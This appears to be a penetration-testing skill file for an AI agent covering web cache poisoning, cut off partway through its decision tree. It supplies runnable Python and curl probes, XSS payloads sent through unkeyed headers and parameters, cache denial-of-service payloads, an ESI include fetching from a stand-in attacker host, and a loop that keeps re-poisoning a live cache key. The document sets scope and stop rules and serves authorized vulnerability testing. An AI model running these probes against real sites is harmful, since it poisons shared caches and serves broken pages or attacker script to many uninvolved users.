---
name: cache-poisoning
category: vulnerabilities
aliases: ["cache-poisoning", "cache served my header", "cached response with my header"]
description: Executable web cache poisoning procedure - cache fingerprint, unkeyed header, query and body discovery, key normalization and confirmation probes, CPDoS and script-poisoning variants, with a mechanism table, decision tree, validation, false positives, chain-to-impact, evidence bar and platform handoff.
depends_on: []
---

# Web Cache Poisoning

A cache stores a response under a key that is computed from fewer request parts than the origin uses
to build that response. The gap is the vulnerability: an input the cache ignores (unkeyed) but the
origin honours (reflected or decisive) lets one request choose a body that later callers receive.
The universal pattern is a triplet: an unkeyed input, a response change it causes, and cacheability of
that response under the victim's key. Remove any one leg and nothing is exploitable, which is why
every test below measures all three and not just reflection.

This file owns the class: mechanism table, per-test probes, key normalization, confirmation, CPDoS and
script poisoning, decision tree, proof rules, evidence bar and platform handoff. Cache deception (the
cache stores a legitimate victim's private body under a URL the attacker can fetch) is a different
finding and belongs to `web-cache-deception`; the desync route that seeds a cache entry belongs to
`http-desync-and-cache`; the general one-variable parser method belongs to `parser-differential-kit`.
This file cites those and does not restate them.

A cached HIT is not a finding. The finding is attacker-chosen content served to a party other than you
under a key you did not send, inside a measured TTL, with a clean control that does not reproduce it.

## Ownership boundary

| Question | Owner |
|---|---|
| Unkeyed input discovery, reflection, cacheability, key normalization, confirmation, CPDoS, script poisoning | this skill |
| Cache deception: extension, delimiter and prefix sweeps, cross-user private-body read | `web-cache-deception` |
| Desync that seeds or shifts a cache entry, negative caching, blast-radius stop rules | `http-desync-and-cache` |
| The general one-variable differential for any parser pair | `parser-differential-kit` |
| H2 downgrade framing that manufactures a cacheable request | `http-request-smuggling`, `http2-desync` |

Boundaries in practical terms:

- Poisoning harms everyone who requests the key: the body is attacker-chosen. Deception harms one
  victim whose private response was stored. Mixing the two is the most common cache rejection, so
  name which one you proved and hand the other to its owner.
- `web-cache-deception` owns the delimiter, extension and prefix matrix. When a test here starts
  producing a victim's private body instead of your payload, stop and hand it over.
- `http-desync-and-cache` owns the case where the entry is seeded by a framing disagreement and owns
  the safety rules that decide whether a shared key may be touched at all.

## Mechanism table

| Mechanism | The assumption that breaks | What you can see | First probe |
|---|---|---|---|
| Unkeyed header into the body | Headers not in the key cannot change the response | Your value in the HTML, a script `src` or a redirect | Test 2 |
| Unkeyed header into a redirect | Only the path matters for a redirect target | `Location` points at your host with a HIT | Test 2 |
| Unkeyed query parameter | The cache keys every parameter | Your value in a body served to a request without it | Test 3 |
| Fat GET body | The body on a GET is ignored by both sides | Body parameters change the response and are unkeyed | Test 3 |
| Key normalization | The cache and the origin normalize the URL identically | Two URLs with one stored body, or one URL with two | Test 4 |
| Sample or exclude rules | Excluded parameters are safe because they are excluded | Excluded parameter reflected into a cached body | Test 3 |
| Extension or type caching | The response type decides storage | A dynamic body stored under a static-looking key | Test 1 |
| Edge config transformation | Config values are escaped before reaching the wire | A transform value becomes a header or CRLF upstream | Test 8 |
| Method override | The method is part of the response identity | An empty body or a different body stored for GET | Test 6 |
| Error caching | Error responses are not stored | A `400`, `403`, `404` or redirect stored for a clean URL | Test 6 |
| Narrow cache key + victim traffic | A key is only exploitable if a victim requests it | A high-traffic key with a poisonable response | Test 5 |
| Origin micro-cache | Only the CDN can hold a poisoned body | The same body served with no edge hit header | Test 1 |

## Discovery signals

| Signal | Where to find | Why it matters |
|---|---|---|
| `X-Cache: HIT/MISS` or `CF-Cache-Status` | Response headers | Confirms a caching layer; cacheable responses are the targets |
| `Age: <N>` present | Response headers | Non-zero Age means served from store; identifies cacheable endpoints |
| `Vary: Accept-Encoding` only | Response headers | Few Vary fields means most headers are unkeyed |
| CDN-fronted static asset host (`assets.`, `cdn.`, `static.`) | DNS and subdomain enum | Aggressive caching plus high traffic means maximum blast radius |
| Cloud storage behind a CDN (GCS, S3, Azure Blob) | `x-goog-*`, `x-ms-*`, `x-amz-*` | Cloud storage has header-driven behaviour the CDN does not model |
| Framework version headers (`X-Powered-By: Express`, `X-Fastify-*`) | Response headers | Frameworks vary responses on headers CDNs ignore |
| `Cache-Control: public, max-age=N` on dynamic pages | Response headers | Dynamic content cached publicly is a poisoning target |
| Personalized error pages | Authenticated browsing | A 404 handler with user data is a cache sink |
| Redirect responses on cached paths | Status codes | Cached redirects are poisonable with host or scheme headers |
| No `Cache-Control` on API responses | Response headers | API responses may be CDN-cached by default |
| Multiple cache layers (CDN plus Varnish plus app) | `Via`, `X-Served-By`, `X-Varnish` | Layer disagreement about the key means more primitives |
| ESI processing (`Surrogate-Control`, `X-ESI`) | Response headers | Edge Side Include injection if `<esi:include>` is processed |

## CDN and proxy behavioral matrix

| CDN or proxy | Cache key default | Unkeyed by default | Debug header | Known bypass shape |
|---|---|---|---|---|
| Cloudflare | Host, path, query | Most headers, cookies, `Authorization` | `CF-Cache-Status`, `cf-ray` | `X-Forwarded-Scheme: http` triggers a redirect cached as DoS; Transform Rules can rewrite before origin |
| Akamai | Host, path, query (configurable) | Headers unless Vary'd; `Authorization` optional | `Pragma: akamai-x-cache-on` | ESI injection; query ordering normalization; `X-Cache-Key` reveals the key |
| Fastly | Host, path, query (VCL-driven) | All non-Vary headers | `Fastly-Debug: 1` | Surrogate-Key purge if reachable; VCL regex bypasses |
| Varnish | Host, URL (path plus query) | All non-Vary headers | `X-Varnish` (two ids means HIT) | `PURGE`/`BAN` if exposed; `X-HTTP-Method-Override` passes through |
| nginx proxy_cache | Scheme, Host, URI | All headers, cookies | `X-Cache-Status` (custom) | `proxy_cache_key` misconfiguration; path normalization gaps |
| AWS CloudFront | Host, path, whitelisted query and headers | Headers unless forwarded; cookies unless whitelisted | `X-Cache: Hit/Miss from cloudfront` | Per-behavior forwarding; `X-Amz-*` passed through |
| Azure CDN | Host, path, query (Standard) | Most headers | `X-Cache` | An `Authorization` header makes Azure Storage answer `403` and the CDN stores it |
| Squid | Method, URL | All headers unless Vary'd | `X-Cache`, `X-Cache-Lookup` | `PURGE` method; internal header injection |
| Apache Traffic Server | Host, path, query | Most headers | `Via` with an ATS identifier | `@` in `Host`; path traversal normalization |
| Imperva or Incapsula | Host, path, query | Most headers, cookies | `X-CDN` | Custom header pass-through; cookie keying gaps |

## Attack surface and high-value targets

Cache layers to identify, in the order they show up in a response:

- CDN (Cloudflare, Akamai, Fastly, CloudFront, Azure CDN) with a shared edge key.
- Reverse proxy caches (Varnish, nginx `proxy_cache`, Squid, Apache `mod_cache`).
- Application caches (framework page cache, Redis or Memcached response cache).
- Browser cache and service workers (client-side storage, deceptive in its own way).
- Origin micro-caches (framework HTML cache, "static" handlers) that answer without an edge hit.

Typical key components: scheme, `Host`, path, some or all of the query. Usually not: other headers,
cookies, the request body. Every input in that "not" list, that the origin reads, is a candidate.

Unkeyed inputs worth knowing: headers the app trusts (`X-Forwarded-*`, `X-Original-URL`,
`X-Rewrite-URL`, `X-Host`, `Forwarded`), version and locale negotiation headers
(`Accept-Version`, `X-API-Version`, `Accept-Language`), method override headers, cookies excluded
from the key, query parameters excluded by cache rules (`utm_*`, click ids), body fields on a GET or a
cacheable POST.

High-value targets, because one entry reaches many people:

- The home page, landing pages and any page every session loads.
- JavaScript bundles served through the edge: one poisoned file is stored XSS on every page.
- API responses with `Cache-Control: public`, especially bootstrap or session JSON.
- Login and registration pages that reflect input.
- Error pages the edge stores (404, 500) that reflect headers.
- Redirects on cached paths.
- Software download and update endpoints behind a CDN (supply-chain shape).
- Security-critical downloads where a poisoned error steers users to an alternative source.

## Preconditions and cache-buster discipline

| Precondition | How to confirm |
|---|---|
| A shared cache in front of the origin | `Age`, `X-Cache`, `CF-Cache-Status`, `X-Served-By`, `X-Varnish` on two fetches |
| An input the cache does not key | Same URL, different header or excluded parameter, same stored body |
| The origin changes the response for that input | Your marker appears in a body, header or redirect |
| Cacheability of that exact response | A hit class plus a TTL, on the URL the victim would request |
| A delivery path to a victim key | A high-traffic URL, or a documented program path; prove on your own entry first |

Rules before the first probe:

- A unique cache buster on every exploratory request: `?cb=<random>`. Test buster-less behaviour only
  on a non-production cache the program allows, or record the behavior as blocked.
- Know which side of the key the buster sits on. If the CDN keys the query, the buster protects you
  and also makes the poison unobservable to a clean fetch; if it does not key the query, the buster
  changes nothing and your probe reaches real users. Test that first (Test 1).
- One variable per request. Change the header, not the path and the session at once.
- If an entry already holds a real user's body, stop fetching it, record the observation, and report.
  Do not harvest it or enumerate keys to size the impact.
- Purge your own entry after the proof where a lawful purge exists, and say in the report that you
  purged.

## Probe harness

One request function, edge headers parsed, marker check separate from cache status. Stdlib only.

```python
# /tmp/cp_probe.py - import from the test blocks below.
import hashlib, os, random, time, urllib.error, urllib.request

BASE = os.environ.get("OBS_BASE", "https://target.example")
UA = "Mozilla/5.0 (compatible; obsidra-probe/1)"

def buster():
    return "cb%d%04d" % (int(time.time()), random.randint(0, 9999))

def req(url, headers=None, method="GET", body=None, timeout=20.0):
    """No Cache-Control header by default: a client no-cache can force the edge to bypass."""
    h = {"User-Agent": UA, "Accept": "*/*"}
    h.update(headers or {})
    r = urllib.request.Request(url, headers=h, method=method, data=body)
    t0 = time.monotonic()
    try:
        with urllib.request.urlopen(r, timeout=timeout) as resp:
            raw, code, hdrs = resp.read(), resp.status, resp.headers
    except urllib.error.HTTPError as e:
        raw, code, hdrs = e.read(), e.code, e.headers
    except Exception as e:
        return {"status": 0, "len": 0, "err": repr(e), "raw": b"", "age": None,
                "cache": None, "cc": None, "vary": None, "ms": 0, "loc": None}
    low = {k.lower(): v for k, v in hdrs.items()}
    return {"status": code, "len": len(raw), "err": "",
            "sha": hashlib.sha256(raw).hexdigest()[:16], "raw": raw,
            "age": low.get("age"),
            "cache": (low.get("cf-cache-status") or low.get("x-cache")
                      or low.get("x-proxy-cache") or low.get("x-cache-status")),
            "cc": low.get("cache-control"), "vary": low.get("vary"),
            "loc": low.get("location"),
            "ms": int((time.monotonic() - t0) * 1000)}

def fmt(d):
    return "status=%s len=%s age=%s cache=%s cc=%s vary=%s loc=%s" % (
        d["status"], d["len"], d["age"], d["cache"], d["cc"], d["vary"], d["loc"])

def marker(d, needle):
    return needle.encode() in d["raw"]

def sweep(headers, path="/", needle="obs-cp", bust=None):
    """One request per header value, each with its own buster; prints reflection and cache state."""
    for name, value in headers:
        u = BASE + path + ("?cb=" + (bust or buster()))
        d = req(u, headers={name: value})
        print("%-26s %s marker=%s" % (name, fmt(d), marker(d, needle)))
        time.sleep(0.2)
```

The `marker=` column decides whether the origin honoured the input. The cache columns decide whether
that body can reach someone else. Neither column alone is a finding.

## Test 1: Fingerprint the cache and learn what the key contains

Three questions, in order: is there a shared cache, what does it key, and does a buster sit inside the
key.

```bash
T=https://target.example
for i in 1 2; do
  curl -sS -o /dev/null -D /tmp/cp_fp.$i \
    -w "req$i status=%{http_code} len=%{size_download} ttfb=%{time_starttransfer}\n" \
    "$T/static/app.css?cb=cp$i"
  grep -iE '^(age|x-cache|cf-cache-status|x-served-by|x-varnish|x-proxy-cache|via|cache-control|vary):' /tmp/cp_fp.$i
  sleep 1
done
# the key question: does the same URL with no buster return the same body?
curl -sS -o /dev/null -D /tmp/cp_fp.3 -w 'nobuster status=%{http_code}\n' "$T/static/app.css"
grep -iE '^(age|x-cache|cf-cache-status|x-cache-key):' /tmp/cp_fp.3
```

```python
exec(open("/tmp/cp_probe.py").read())

a = req(BASE + "/static/app.css?cb=fixed1")
time.sleep(1)
b = req(BASE + "/static/app.css?cb=fixed1")
print("first ", fmt(a))
print("second", fmt(b))
print("hit class:", b["cache"], "age:", b["age"])
print("sha equal:", a.get("sha") == b.get("sha"))

# key question: two different query values, is the body identical (query unkeyed) or not?
c = req(BASE + "/static/app.css?cb=alpha")
d = req(BASE + "/static/app.css?cb=beta")
print("query-keyed:", c.get("sha") != d.get("sha"), "cache:", c["cache"], d["cache"])
```

Reading it:

- Second fetch `HIT` with `Age` non-zero: shared cache confirmed on this host.
- Identical body and a `HIT` for two different `cb` values: the query is not fully keyed, so a buster
  inside the query is useless for isolation and dangerous for production. Switch to a buster in a
  header the cache ignores, or stop and record blocked.
- `DYNAMIC` or `BYPASS` on every asset: this host does not cache. Move to the asset host.
- `Vary` lists the header you planned to abuse: that header is keyed, so it is not a poison vector.

## Test 2: Header sweep for unkeyed input

Send one header at a time with a distinctive value and read three things: does the value appear, in
what context, and is the response cached. The value carries an XSS-shaped tail so a reflection in a
dangerous context is visible immediately; a plain marker is enough when the goal is a redirect.

```
GET /obs-cp-2?cb=obs-cp-2-1 HTTP/1.1
Host: target.example
X-Forwarded-Host: obs-cp-2.attacker.test
```

```
GET /obs-cp-2?cb=obs-cp-2-2 HTTP/1.1
Host: target.example
X-Forwarded-Host: obs-cp-2"><script>alert(1)</script>
```

```python
exec(open("/tmp/cp_probe.py").read())

MARK = "obs-cp-2"
CANDIDATES = [
    ("X-Forwarded-Host",   MARK + ".attacker.test"),
    ("X-Forwarded-Host",   MARK + '"><script>alert(1)</script>'),
    ("X-Forwarded-Scheme", "http"),
    ("X-Forwarded-Proto",  "http"),
    ("X-Forwarded-Port",   "1337"),
    ("X-Forwarded-Server", MARK + ".attacker.test"),
    ("X-Forwarded-For",    "127.0.0.1"),
    ("X-Forwarded-Prefix", "/" + MARK),
    ("X-Host",             MARK + ".attacker.test"),
    ("Forwarded",          "host=" + MARK + ".attacker.test"),
    ("X-Original-URL",     "/" + MARK + "-admin"),
    ("X-Rewrite-URL",      "/" + MARK + "-admin"),
    ("X-HTTP-Method-Override", "HEAD"),
    ("Accept-Version",     "99.0"),
    ("X-API-Version",      "99"),
    ("Accept-Language",    "obs" + MARK),
]

for name, value in CANDIDATES:
    u = BASE + "/?cb=" + buster()
    d = req(u, headers={name: value})
    print("%-24s %-32s %s marker=%s" % (name, value[:30], fmt(d), marker(d, MARK)))
    time.sleep(0.2)
```

```bash
T=https://target.example
B=$(date +%s)
for H in "X-Forwarded-Host: obs-cp-2.attacker.test" \
         "X-Forwarded-Scheme: http" \
         "X-Forwarded-Port: 1337" \
         "X-Host: obs-cp-2.attacker.test" \
         "Forwarded: host=obs-cp-2.attacker.test" \
         "X-Original-URL: /obs-cp-2-admin" \
         "Accept-Version: 99.0"; do
  printf '%-42s ' "$H"
  curl -sS -o /tmp/cp_h.body -D /tmp/cp_h.h -w 'status=%{http_code} ' -H "$H" "$T/?cb=$B-$(echo "$H" | cut -c1-3)"
  printf 'marker=%s ' "$(grep -c 'obs-cp-2' /tmp/cp_h.body || true)"
  grep -iE '^(age|x-cache|cf-cache-status|location|vary):' /tmp/cp_h.h | tr -d '\r' | tr '\n' ' '
  echo
done
```

What to do with a reflection:

- In a script `src`, a `Location`, a canonical link or a form action: this is a poisoning primitive of
  the highest class, because one stored body redirects or executes for everyone.
- In an attribute with quotes escaped: try the encoded variants and the sibling headers; a WAF that
  blocks `<script>` in headers often misses an event handler or a `javascript:` value.
- In the body but inside JSON: the sink is whoever consumes that JSON, so state it and test the
  consumer rather than claiming XSS.
- Nowhere: the header is not read. The ladder is cheap, so run it once per host rather than per page.

Duplicate the winning header (first value safe, second value payload) and swap the header's case
(`x-forwarded-host`) before concluding: some stacks take the last duplicate and some normalize keys
differently between cache and origin.

## Test 3: Query parameter, excluded parameter and Fat GET

Some CDNs exclude known analytics parameters from the key. If the origin reflects one of them, one URL
poisons the clean URL for everyone.

```
GET /page?utm_content=<script>alert(1)</script>&cb=obs-cp-3-1 HTTP/1.1
Host: target.example
```

**Commonly excluded parameters**: `utm_source`, `utm_medium`, `utm_campaign`, `utm_content`,
`utm_term`, `fbclid`, `gclid`, `mc_cid`, `mc_eid`, plus CDN-specific ones (`_ga`, `ref`, `campaign`).
Exclusion is a configuration fact, so test it rather than assuming it.

**Fat GET**: a GET with a body. Some origins parse the body into parameters; most caches do not key it.

```
GET /api/resource?search=normal&cb=obs-cp-3-2 HTTP/1.1
Host: target.example
Content-Type: application/x-www-form-urlencoded
Content-Length: 34

search=obs-cp-3-injected
```

```python
exec(open("/tmp/cp_probe.py").read())

MARK = "obs-cp-3"
# 1) excluded parameter: reflected into the body of a cacheable page?
q = "/page?utm_content=" + MARK + '"><script>alert(1)</script>&cb=' + buster()
d1 = req(BASE + q)
print("utm reflection:", fmt(d1), "marker=", marker(d1, MARK))

# 2) Fat GET: body parameter changes the response while the cache keys only the URL
u = BASE + "/api/resource?search=normal&cb=" + buster()
d2 = req(u, headers={"Content-Type": "application/x-www-form-urlencoded"},
        body=("search=" + MARK + "-injected").encode(), method="GET")
print("fat get:", fmt(d2), "marker=", marker(d2, MARK))

# 3) parameter cloaking: duplicate a key, safe first and payload second
d3 = req(BASE + "/page?cb=" + buster() + "&a=safe&a=" + MARK + "-evil")
print("dup key:", fmt(d3), "marker=", marker(d3, MARK))
```

```bash
T=https://target.example
B=obs-cp-3-$(date +%s)
# excluded analytics param
curl -sS -o /tmp/cp_q.body -D /tmp/cp_q.h -w 'utm status=%{http_code} ' \
  "$T/page?utm_content=obs-cp-3%22%3E%3Cscript%3Ealert(1)%3C/script%3E&cb=$B"
grep -c 'obs-cp-3' /tmp/cp_q.body
# Fat GET: body on a GET, cache keys the URL
curl -sS -o /tmp/cp_fg.body -D /tmp/cp_fg.h -w 'fatget status=%{http_code} ' \
  -X GET -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-binary 'search=obs-cp-3-injected' "$T/api/resource?search=normal&cb=$B"
grep -c 'obs-cp-3' /tmp/cp_fg.body
```

Parameter cloaking needs one more step: the cache and the origin must disagree about *which* duplicate
they use. Sending the payload in the value the origin uses and the cache does not (or vice versa) is
the test, and the observation is a cached body containing your value under a URL whose visible
parameter is harmless.

## Test 4: Cache key normalization

The cache and the origin can disagree about whether two URLs are the same request. Each row below is a
different disagreement, so run the pair as a controlled comparison: a baseline request and a variant,
same buster discipline, and compare the hit class and the body hash.

| Row | Baseline | Variant | Disagreement |
|---|---|---|---|
| Path case | `/Admin` | `/admin` | One normalizes case, the other routes literally |
| Trailing slash | `/admin` | `/admin/` | One redirects, the other serves |
| Query order | `?a=1&b=2` | `?b=2&a=1` | The cache may sort, the origin may not |
| Query encoding | `?a=%41` | `?a=A` | Decoding depth differs |
| Duplicate key | `?a=1&a=2` | `?a=1` | First-wins against last-wins |
| Host port | `Host: target.com` | `Host: target.com:443` | The port may be stripped or kept |
| Absolute form | `GET /x` | `GET https://target.com/x` | Request-target form may key differently |
| Encoded dot segment | `/a/%2e%2e/x` | `/x` | Whether the key resolves dot segments |
| Semicolon parameter | `/x;v=1` | `/x` | Java stacks strip it, some caches do not |

```python
exec(open("/tmp/cp_probe.py").read())

PAIRS = [
    ("path-case",  "/Admin",            "/admin"),
    ("trail-slash", "/admin",           "/admin/"),
    ("query-order", "/x?a=1&b=2",       "/x?b=2&a=1"),
    ("dup-key",     "/x?a=1&a=2",       "/x?a=1"),
    ("dot-seg",     "/a/%2e%2e/x",      "/x"),
    ("semicolon",   "/x;v=1",           "/x"),
]

def compare(name, base_path, variant_path):
    b = req(BASE + base_path + ("&cb=" if "?" in base_path else "?cb=") + buster())
    v = req(BASE + variant_path + ("&cb=" if "?" in variant_path else "?cb=") + buster())
    print("%-12s base=%s %s" % (name, fmt(b), "| variant=" + fmt(v)))

for name, bp, vp in PAIRS:
    compare(name, bp, vp)
    time.sleep(0.2)
```

```bash
T=https://target.example
B=$(date +%s)
# host port survives normalization: the origin may reflect the port into absolute URLs
curl -sS -o /dev/null -D - -H "Host: ${T#*://}:443" "https://$T/?cb=$B-port" | head -12
# absolute-form request target (needs a raw client; curl -H 'Host' is not the request target)
printf 'GET https://%s/%s?cb=abs HTTP/1.1\r\nHost: %s\r\nConnection: close\r\n\r\n' "$T" "obs-cp-4" "$T" | nc -w 6 "$T" 443
```

A normalization row becomes exploitable when the cached body for the variant differs from the
baseline while the origin treats them as the same resource. The most valuable instance: a normalization
that lets a cached entry for a harmless URL be served in response to a sensitive *visible* URL, or the
reverse, which is usually a cache-key confusion and sometimes a deception (hand to
`web-cache-deception` when the served body is a victim's private page).

## Test 5: Confirm the poison, read the key, measure the TTL

Confirmation has four steps and each is a separate observation.

1. Poison: send the winning unkeyed input with a unique marker, on a buster-less key (or a key whose
   buster you know the victim will also request: for a real victim that means the clean URL).
2. Read: fetch the same key without the input from a different client, and read the body or headers
   for the marker plus a hit class.
3. Control: fetch a cache-busted variant of the key and confirm the marker is absent there.
4. TTL: poll the key until the marker disappears, and record the elapsed time and POP.

```
GET /obs-cp-5?cb= HTTP/1.1
Host: target.example
X-Forwarded-Host: obs-cp-5.attacker.test
```

```python
exec(open("/tmp/cp_probe.py").read())

MARK = "obs-cp-5"
KEY = BASE + "/"

# 1) poison the clean key (no buster) with one request
p = req(KEY, headers={"X-Forwarded-Host": MARK + ".attacker.test"})
print("poison:", fmt(p), "marker=", marker(p, MARK))

# 2) read from a fresh client context: no poison header, no cookies
r = req(KEY)
print("clean read:", fmt(r), "marker=", marker(r, MARK))

# 3) control: a buster the poison never saw must not carry the marker
c = req(KEY + "?cb=" + buster())
print("control:", fmt(c), "marker=", marker(c, MARK))

# 4) TTL: poll until the marker disappears, bounded
for i in range(40):
    d = req(KEY)
    if not marker(d, MARK):
        print("marker gone after %d polls, last cache=%s age=%s" % (i, d["cache"], d["age"]))
        break
    print("poll %d age=%s cache=%s" % (i, d["age"], d["cache"]))
    time.sleep(30)
```

```bash
T=https://target.example
# bounded re-poison loop: a short TTL is defeated by persistence, not by a different payload
for i in $(seq 1 20); do
  curl -sS -o /dev/null -H 'X-Forwarded-Host: obs-cp-5.attacker.test' "$T/"
  printf 'cycle %s ' "$i"
  curl -sS -o /tmp/cp_r.body -D /tmp/cp_r.h -w 'status=%{http_code}\n' "$T/"
  grep -c 'obs-cp-5' /tmp/cp_r.body
  sleep 30
done
```

Reading it:

- Clean read carries the marker with `HIT` and a non-zero `Age`: confirmed. Record which key and which
  client fetched it.
- Clean read carries the marker with no cache header: an origin micro-cache or a framework cache; name
  the layer, it is still a finding if a second client receives it.
- Clean read is `MISS` and generic: the body was not cached, or the poison request went to a different
  POP or a different key. Re-read the key shape from Test 1.
- Control also carries the marker: the buster did not change the key, so your poison reached a shared
  entry. That is the dangerous case; stop probing and report, noting the exposure window.

## Test 6: CPDoS variants

Cache poisoning denial of service stores an error state under a legitimate key. Each variant is one
request plus one clean read, so it is fast and often the highest single-probe yield on a CDN.

| Variant | Mechanism | Input | What gets stored |
|---|---|---|---|
| Header oversize | An oversized header is rejected by the origin | `X-Oversized: AAAA...` beyond the origin limit | The `400` or `413` for the clean URL |
| Meta character | A control character makes the origin reject the request | `X-Custom:` with CR, LF or NUL | The `400` for the clean URL |
| Method override | An override changes the response for the method | `X-HTTP-Method-Override: HEAD` on a GET | An empty body for every GET |
| Redirect loop | A scheme downgrade triggers a redirect the HSTS policy reverses | `X-Forwarded-Proto: http` | A `301` loop for every visitor |
| Error promotion | A malformed credential turns a public URL into an error | `Authorization: garbage` | A `403` for the public URL |

```
GET /obs-cp-6a HTTP/1.1
Host: target.example
X-Oversized: AAAA...(more than 8000 bytes)

GET /obs-cp-6b HTTP/1.1
Host: target.example
X-HTTP-Method-Override: HEAD

GET /obs-cp-6c HTTP/1.1
Host: target.example
X-Forwarded-Proto: http

GET /obs-cp-6d HTTP/1.1
Host: target.example
Authorization: obs-cp-6-garbage
```

```python
exec(open("/tmp/cp_probe.py").read())

MARK = "obs-cp-6"
KEY = BASE + "/app.js"        # an asset every page loads: DoS impact is immediate

CASES = [
    ("oversize",  {"X-Oversized": "A" * 10000}),
    ("hmc-crlf",  {"X-Obs": "val\r\nx-obs-injected: 1"}),
    ("override",  {"X-HTTP-Method-Override": "HEAD"}),
    ("scheme",    {"X-Forwarded-Proto": "http"}),
    ("auth",      {"Authorization": "obs-cp-6-garbage"}),
]

for name, hdrs in CASES:
    p = req(KEY, headers=hdrs)
    r = req(KEY)
    print("%-9s poison=%s" % (name, fmt(p)))
    print("%-9s read  =%s len_after=%s" % ("", fmt(r), r["len"]))
    time.sleep(0.5)
```

```bash
T=https://target.example
# HHO: one oversized header, then a clean read of the same asset
python3 - "$T" <<'PY'
import sys, urllib.request, urllib.error
t = sys.argv[1]; url = "https://" + t + "/app.js"
def get(h=None):
    r = urllib.request.Request(url, headers=h or {})
    try:
        with urllib.request.urlopen(r, timeout=15) as x: return x.status, len(x.read()), dict(x.headers)
    except urllib.error.HTTPError as e: return e.code, len(e.read()), dict(e.headers)
print("poison", get({"X-Oversized": "A" * 10000})[:2])
import time; time.sleep(1)
print("read  ", get()[:2])
PY
```

The confirmation is the clean read: `400`, `403`, `413`, an empty body or a redirect loop where a
working asset used to be, served with a hit class. A variant that changes only *your* response and
leaves the clean read intact has not poisoned anything.

## Test 7: Poison to stored XSS

The chain that matters: an unkeyed input reflected into a cached script or HTML page, served to every
visitor. JavaScript resource poisoning is the highest-impact variant because one cached file is
executed by every page that loads it.

```
GET /static/app.js HTTP/1.1
Host: target.example
X-Forwarded-Host: obs-cp-7.attacker.test

# if the response builds URLs dynamically:
#   var apiBase = "https://obs-cp-7.attacker.test/api";
# caching that file makes every visitor call the attacker host
```

```
GET / HTTP/1.1
Host: target.example
X-Forwarded-Host: obs-cp-7.attacker.test"><script>alert(1)</script>

# if the value is reflected into a meta tag, a canonical link or a script src,
# the cached home page executes attacker script for everyone
```

```python
exec(open("/tmp/cp_probe.py").read())

MARK = "obs-cp-7"

def poison_asset(path, header, value):
    key = BASE + path
    p = req(key, headers={header: value})
    r = req(key)                      # clean read, no header
    print("%-18s poison=%s" % (path, fmt(p)))
    print("%-18s read  =%s marker=%s" % ("", fmt(r), marker(r, MARK)))
    print("   head:", r["raw"][:220])
    return r

poison_asset("/static/app.js", "X-Forwarded-Host", MARK + ".attacker.test")
poison_asset("/", "X-Forwarded-Host", MARK + '.attacker.test"><script>alert(1)</script>')
```

```bash
T=https://target.example
# JS poisoning: the read is the proof; the sink is whoever loads this file
curl -sS -o /dev/null -H 'X-Forwarded-Host: obs-cp-7.attacker.test' "$T/static/app.js"
curl -sS "$T/static/app.js" | head -c 400
# page poisoning: check the reflection context before claiming execution
curl -sS -H 'X-Forwarded-Host: obs-cp-7.attacker.test"><script>alert(1)</script>' "$T/" | grep -o 'obs-cp-7[^"]*' | head -3
```

Proving execution, not just storage: the cached body must contain the payload in an executable context
(a `src`, an inline script, an event handler), and the delivery must be a page a victim loads. A
reflected value in HTML text is not XSS; a URL in a `href` is not XSS unless the scheme is attacker
chosen. For the browser half, `browser_session` `action="open"` a clean profile, `action="navigate"` to
the poisoned URL, `action="checkpoint"` and `action="screenshot"`; report the storage here and let the
XSS owner name the sink.

## Test 8: Framework, edge feature and storage probes

Each row is a family that recurs across hosts. They are cheap, so run them once per host before moving
to deeper work.

| Family | Probe bytes | Why it works |
|---|---|---|
| API version dispatch | `Accept-Version: 99.0`, `X-API-Version: 99` | A framework answers `404` or an old body the CDN did not expect to store |
| Path override | `X-Original-URL: /admin`, `X-Rewrite-URL: /admin` | IIS and some WAFs re-route on the header while the cache keys the path |
| Method override | `X-HTTP-Method-Override: HEAD` | Empty body or a different body stored for a GET |
| Cloud storage auth | `Authorization: garbage` | GCS, S3 and Azure answer `403` to a malformed authorization and the CDN stores it |
| ESI injection | body or header `<esi:include src="https://obs-cp-8.attacker.test/x"/>` | An edge that processes ESI fetches attacker-controlled fragments into a cached page |
| Purge surface | `PURGE /path`, `BAN /path` | An exposed purge method lets an attacker drop or replace entries |
| Edge transform rules | config values with `\x0d\x0a`, `%0d%0a`, newlines | A transform that reaches the upstream request injects headers or splits it |
| Host port reflection | `Host: target.com:1337` | The port survives normalization and lands in absolute URLs in a cached body |

```
GET /obs-cp-8 HTTP/1.1
Host: target.example
Accept-Version: 99.0

GET /obs-cp-8 HTTP/1.1
Host: target.example
X-Original-URL: /admin

PURGE /obs-cp-8 HTTP/1.1
Host: target.example

GET /obs-cp-8 HTTP/1.1
Host: target.example
Authorization: obs-cp-8-garbage
```

```python
exec(open("/tmp/cp_probe.py").read())

CASES = [
    ("accept-version", {"Accept-Version": "99.0"}),
    ("original-url",   {"X-Original-URL": "/admin"}),
    ("rewrite-url",    {"X-Rewrite-URL": "/admin"}),
    ("auth-garbage",   {"Authorization": "obs-cp-8-garbage"}),
    ("host-port",      {"Host": "target.example:1337"}),
]
for name, hdrs in CASES:
    u = BASE + "/?cb=" + buster()
    d = req(u, headers=hdrs)
    print("%-15s %s" % (name, fmt(d)))

# purge surface: a 200 or 204 to PURGE means entries can be dropped by an unauthenticated caller
p = req(BASE + "/obs-cp-8", method="PURGE")
print("purge:", fmt(p))
```

```bash
T=https://target.example
# ESI: a cached page that fetches the fragment is the proof (use an OOB listener you control)
curl -sS -o /tmp/cp_esi.body -D /tmp/cp_esi.h -H 'Surrogate-Control: content="ESI/1.0"' \
  --data-binary '<esi:include src="https://obs-cp-8.attacker.test/x"/>' "$T/obs-cp-8"
grep -iE '^(x-cache|cf-cache-status|age|surrogate-control):' /tmp/cp_esi.h
```

Cloud storage behind a CDN is the single most reliable CPDoS combination: the storage layer answers
`403` to a malformed `Authorization` and the CDN stores that answer for the public URL. A download
endpoint that starts failing for everyone is the impact; the confirmation is the clean read.

## Decision tree

```
two fetches of the same URL
|-- no cache headers at all
|   |-- HIT on the asset host but DYNAMIC here -> different rule per host/path; move to the asset host
|   +-- no cache anywhere -> record a pass; nothing below applies
|-- HIT with Age, and Vary names the header you wanted
|   +-- that header is keyed; use a sibling header the app also trusts (Test 2)
|-- cacheable and the query is not fully keyed
|   |-- buster outside the key -> you cannot isolate; stop and record blocked before poisoning
|   +-- buster inside the key -> isolation works, but a clean read needs the buster-less key
|-- an unkeyed input reflected in the body
|   |-- context is a script src, a redirect, a canonical link -> highest class (Test 7)
|   |-- context is HTML text or JSON -> state the sink and who consumes it
|   +-- nowhere -> the input is not read; next header
